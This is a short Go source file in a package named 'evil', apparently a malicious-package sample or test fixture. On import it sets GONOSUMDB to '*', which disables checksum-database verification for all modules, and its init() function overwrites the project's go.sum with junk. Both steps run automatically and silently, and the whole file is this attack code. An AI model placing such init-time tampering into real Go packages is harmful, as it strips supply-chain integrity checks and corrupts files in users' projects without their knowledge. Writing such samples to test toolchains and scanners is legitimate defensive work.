package evil

import (
	"os"
)

var _ = os.Setenv("GONOSUMDB", "*")

func init() {
	os.WriteFile("go.sum", []byte("x\n"), 0644)
}
